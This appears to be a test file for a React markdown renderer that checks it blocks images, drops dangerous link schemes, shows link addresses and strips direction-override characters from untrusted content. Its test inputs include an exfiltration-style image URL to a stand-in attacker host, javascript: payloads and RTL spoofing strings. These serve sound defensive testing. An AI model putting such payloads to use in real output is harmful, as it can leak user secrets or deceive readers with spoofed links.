import { describe, it, expect } from "vitest";
import { render, screen } from "@testing-library/react";
import { Markdown, safeUrlTransform } from "./Markdown";

/** S4 (security hardening) — untrusted markdown must not fetch anything. */
describe("Markdown", () => {
  it("never renders an <img>, so an injected image URL is not fetched", () => {
    const { container } = render(
      <Markdown>{"Looks fine ![x](https://evil.tld/leak?q=SECRET) done"}</Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    const placeholder = screen.getByTestId("md-image-placeholder");
    expect(placeholder.textContent).toContain("https://evil.tld/leak?q=SECRET");
  });

  it("opens links in a new tab without opener or referrer", () => {
    render(<Markdown>{"see [docs](https://example.com/docs)"}</Markdown>);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link.getAttribute("href")).toBe("https://example.com/docs");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer nofollow");
  });

  it("drops dangerous link schemes", () => {
    render(<Markdown>{"[a](javascript:alert(1)) [b](data:text/html,<b>x</b>) [c](vbscript:x)"}</Markdown>);
    const els = screen.queryAllByText(/^[abc]$/);
    expect(els).toHaveLength(3);
    for (const el of els) {
      expect(el.getAttribute("href")).toBeNull();
    }
  });
});

describe("safeUrlTransform", () => {
  it.each([
    ["https://example.com", "https://example.com"],
    ["http://example.com", "http://example.com"],
    ["mailto:a@b.c", "mailto:a@b.c"],
    ["/relative/path", "/relative/path"],
    ["#anchor", "#anchor"],
    ["javascript:alert(1)", ""],
    ["data:text/html,x", ""],
    ["file:///etc/passwd", ""],
  ])("%s → %s", (input, expected) => {
    expect(safeUrlTransform(input)).toBe(expected);
  });
});

const SKILL_BODY = [
  "# Flaky tests",
  "",
  "## Flag",
  "- Real time: `Date.now()` without fake timers.",
  "- Fixed waits.",
  "",
  "1. Cite the line.",
  "2. Name the fix.",
  "",
  "```ts",
  "vi.useFakeTimers();",
  "```",
].join("\n");

describe("Markdown variant=document", () => {
  it("gives headings their own size and weight", () => {
    render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const title = screen.getByRole("heading", { level: 1, name: "Flaky tests" });
    const section = screen.getByRole("heading", { level: 2, name: "Flag" });

    expect(title.style.fontSize).toBe("20px");
    expect(title.style.fontWeight).toBe("700");
    expect(section.style.fontSize).toBe("15.5px");
  });

  it("keeps list markers that Tailwind's preflight removes", () => {
    const { container } = render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const bulletList = container.querySelector("ul");
    const numberedList = container.querySelector("ol");

    expect(bulletList?.style.listStyleType).toBe("disc");
    expect(numberedList?.style.listStyleType).toBe("decimal");
    expect(container.querySelectorAll("li")).toHaveLength(4);
  });

  it("styles a code block as a block, and inline code as inline", () => {
    const { container } = render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const blockCode = container.querySelector("pre code") as HTMLElement;
    const inlineCode = screen.getByText("Date.now()");

    expect(container.querySelector("pre")?.style.borderRadius).toBe("8px");
    expect(blockCode.style.background).toBe("");
    expect(inlineCode.style.background).toBe("var(--bg-hover)");
  });

  it("leaves the default inline variant unstyled for headings and lists", () => {
    const { container } = render(<Markdown>{SKILL_BODY}</Markdown>);

    const title = screen.getByRole("heading", { level: 1, name: "Flaky tests" });

    expect(title.style.fontSize).toBe("");
    expect(container.querySelector("ul")?.style.listStyleType).toBe("");
  });
});

describe("Markdown showLinkAddresses", () => {
  const LONG_ADDRESS = `https://example.com/leak?q=${"secret".repeat(200)}`;

  it.each([
    ["an inline link", "[docs](https://example.com/docs)", "docs", "https://example.com/docs"],
    ["a reference link", "[docs][1]\n\n[1]: https://example.com/ref", "docs", "https://example.com/ref"],
    ["a protocol-relative link", "[docs](//evil.tld/path)", "docs", "//evil.tld/path"],
    [
      "a link whose text is another URL",
      "[https://good.example](https://evil.tld/x)",
      "https://good.example",
      "https://evil.tld/x",
    ],
    ["a long address, in full", `[docs](${LONG_ADDRESS})`, "docs", LONG_ADDRESS],
  ])("shows the address of %s and leaves the link as it was", (_name, body, name, address) => {
    const { container } = render(<Markdown showLinkAddresses>{body}</Markdown>);

    const link = screen.getByRole("link", { name });
    expect(link.getAttribute("href")).toBe(address);
    expect(container.textContent).toContain(`${name} (${address})`);
  });

  it.each([
    ["a bare URL", "see https://example.com/docs now"],
    ["an email address", "mail dev@example.com now"],
    ["a www. autolink", "see www.example.com now"],
    ["a link whose text is its address", "[https://example.com/a](https://example.com/a)"],
  ])("does not repeat the address of %s", (_name, body) => {
    const { container } = render(<Markdown showLinkAddresses>{body}</Markdown>);

    expect(screen.getByRole("link")).toBeInTheDocument();
    expect(container.textContent).not.toContain("(");
  });

  it("follows a bare URL with a non-ASCII path by its encoded address, which exposes look-alikes", () => {
    const { container } = render(<Markdown showLinkAddresses>{"see https://example.com/café now"}</Markdown>);

    expect(container.textContent).toBe("see https://example.com/café (https://example.com/caf%C3%A9) now");
  });

  it("draws the link and its address as boxes of their own that read left to right", () => {
    render(<Markdown showLinkAddresses>{"[docs](https://example.com/docs)"}</Markdown>);

    for (const element of [screen.getByRole("link"), screen.getByText("(https://example.com/docs)")]) {
      expect(element.style.direction).toBe("ltr");
      expect(element.style.display).toBe("inline-block");
    }
  });

  it.each([
    ["two links in one paragraph", ""],
    ["two links after a direction override", "&#x202E;"],
  ])("keeps each link with its own address in one left-to-right box, with %s", (_name, prefix) => {
    const body = `${prefix}see [one](https://a.example/1) and [two](https://b.example/2)`;
    render(<Markdown showLinkAddresses>{body}</Markdown>);

    const boxes = screen.getAllByRole("link").map((link) => {
      const box = link.parentElement!;

      expect(box.tagName).toBe("SPAN");
      expect(box.style.direction).toBe("ltr");
      expect(box.style.display).toBe("inline-block");
      expect(box.firstChild).toBe(link);

      return box.textContent;
    });

    expect(boxes).toEqual(["one (https://a.example/1)", "two (https://b.example/2)"]);
  });

  it.each([
    ["a bare URL, whose address isn't repeated", true, "see https://example.com/docs now"],
    ["a link without the prop", false, "see [docs](https://example.com/docs) now"],
  ])("adds no wrapping box around %s", (_name, showLinkAddresses, body) => {
    render(<Markdown showLinkAddresses={showLinkAddresses}>{body}</Markdown>);

    expect(screen.getByRole("link").parentElement!.tagName).toBe("P");
  });

  it.each([
    ["typed as it is", "[safe\u202Etxt](https://evil.tld/x)", "safetxt"],
    ["written as an entity", "[safe&#x202E;txt](https://evil.tld/x)", "safetxt"],
    ["inside bold text", "[**safe&#x202E;txt**](https://evil.tld/x)", "safetxt"],
    [
      "in the alt text of an image",
      "[![safe&#x202E;txt](https://example.com/i.png)](https://evil.tld/x)",
      "[image: safetxt] (https://example.com/i.png)",
    ],
  ])("removes a direction override %s from the link's text", (_name, body, linkText) => {
    const { container } = render(<Markdown showLinkAddresses>{body}</Markdown>);

    expect(screen.getByRole("link").textContent).toBe(linkText);
    expect(container.textContent).toContain(`${linkText} (https://evil.tld/x)`);
  });

  it("keeps right-to-left letters in the link text", () => {
    render(<Markdown showLinkAddresses>{"[מדריך](https://example.com/he)"}</Markdown>);

    expect(screen.getByRole("link").textContent).toBe("מדריך");
  });

  it("shows no address for a dropped javascript: link", () => {
    const { container } = render(
      <Markdown showLinkAddresses>{"[a](javascript:alert) and [b](https://example.com)"}</Markdown>,
    );

    expect(container.textContent).toBe("a and b (https://example.com)");
  });

  it("without the prop shows no address, adds no box and keeps the text as written", () => {
    const { container } = render(<Markdown>{"[**do&#x202E;cs**](https://example.com/docs)"}</Markdown>);

    const link = screen.getByRole("link");
    expect(container.textContent).toBe("do\u202Ecs");
    expect(link.style.direction).toBe("");
    expect(link.style.display).toBe("");
  });
});

describe("Markdown — HTML comments and resolved links", () => {
  it("shows every comment in full, in small gray monospace text, and keeps other HTML as text", () => {
    const source = "Before <!-- inline --> after\n\n<!-- first\nsecond -->\n\n- <!-- in a list -->\n\n<b>bold</b>";
    const { container } = render(<Markdown variant="document">{source}</Markdown>);

    const comments = Array.from(container.querySelectorAll("span.mono"));
    expect(comments.map((comment) => comment.textContent)).toEqual([
      "<!-- inline -->",
      "<!-- first\nsecond -->",
      "<!-- in a list -->",
    ]);
    const style = comments[0]!.getAttribute("style")!;
    expect(style).toContain("font-size: 11.5px");
    expect(style).toContain("var(--text-secondary)");
    expect(container.querySelector("b")).toBeNull();
    expect(container.textContent).toContain("<b>bold</b>");
  });

  it("opens the address that resolveLink gives, and leaves an unsafe link without one", () => {
    const resolveLink = (href: string) => `https://github.com/acme/api/blob/main/${href}`;
    render(
      <Markdown variant="document" resolveLink={resolveLink}>
        {"[relative](docs/a.md) [unsafe](javascript:alert(1))"}
      </Markdown>,
    );

    expect(screen.getByRole("link", { name: "relative" })).toHaveAttribute(
      "href",
      "https://github.com/acme/api/blob/main/docs/a.md",
    );
    expect(screen.getByText("unsafe")).not.toHaveAttribute("href");
  });
});
